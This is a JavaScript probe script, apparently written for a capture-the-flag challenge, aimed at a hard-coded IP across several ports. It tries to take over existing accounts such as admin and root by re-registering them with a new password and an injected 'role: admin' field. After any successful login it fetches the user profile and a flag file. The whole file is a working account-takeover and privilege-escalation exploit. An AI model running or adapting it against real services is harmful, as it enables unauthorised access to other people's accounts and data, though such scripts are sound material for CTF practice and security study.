// probe58: 注册已存在用户名时，密码/role 是否在校验前被写入（register-as-upsert 检验）
const HOST = '110.42.47.164';
const PORTS = [32042, 32044, 32046, 32052, 32056, 32062, 32071, 32074, 32078, 32088, 32097];
const SEEDS = ['admin', 'administrator', 'root', 'coinsheep', 'isctf', 'owner', 'webmaster', 'master', 'sys', 'web', 'www', 'tmp', 'dev', 'ftp', 'dns'];

const j = async (port, path, opt = {}) => {
  const r = await fetch(`http://${HOST}:${port}${path}`, opt);
  const t = await r.text();
  let d; try { d = JSON.parse(t); } catch { d = t; }
  return { status: r.status, data: d, sid: (r.headers.get('set-cookie') || '').match(/sid=([0-9a-f]{32})/)?.[1], raw: t };
};
const post = (port, path, body, ct = 'application/json') => j(port, path, { method: 'POST', headers: { 'content-type': ct }, body });

(async () => {
  for (const port of PORTS) {
    console.log(`\n=== ${port}`);
    for (const name of SEEDS) {
      const pw = 'Qz!' + Math.random().toString(36).slice(2, 10) + 'Aa9';
      // 1) 注册同名（应 409）
      const r1 = await post(port, '/api/register', JSON.stringify({ username: name, password: pw }));
      // 2) 立刻用该密码登录
      const r2 = await post(port, '/api/login', JSON.stringify({ username: name, password: pw }));
      let extra = '';
      if (r2.status === 200 && r2.sid) {
        const m = await j(port, '/api/me', { headers: { cookie: 'sid=' + r2.sid } });
        const c = await j(port, '/cos/blog-assets-1250000000/flag-part2.txt', { headers: { cookie: 'sid=' + r2.sid } });
        extra = `  !!! me=${JSON.stringify(m.data)} cos=${c.status}:${c.raw.length}${c.status === 200 ? ' FLAG=' + c.raw : ''}`;
      }
      // 3) 注册同名 + role:admin
      const r3 = await post(port, '/api/register', JSON.stringify({ username: name, password: pw, role: 'admin' }));
      const r4 = await post(port, '/api/login', JSON.stringify({ username: name, password: pw }));
      let extra2 = '';
      if (r4.status === 200 && r4.sid) {
        const m = await j(port, '/api/me', { headers: { cookie: 'sid=' + r4.sid } });
        const c = await j(port, '/cos/blog-assets-1250000000/flag-part2.txt', { headers: { cookie: 'sid=' + r4.sid } });
        extra2 = `  !!! me=${JSON.stringify(m.data)} cos=${c.status}:${c.raw.length}${c.status === 200 ? ' FLAG=' + c.raw : ''}`;
      }
      console.log(`  ${name.padEnd(14)} reg=${r1.status} login=${r2.status}${extra} | reg+role=${r3.status} login=${r4.status}${extra2}`);
    }
  }
})();
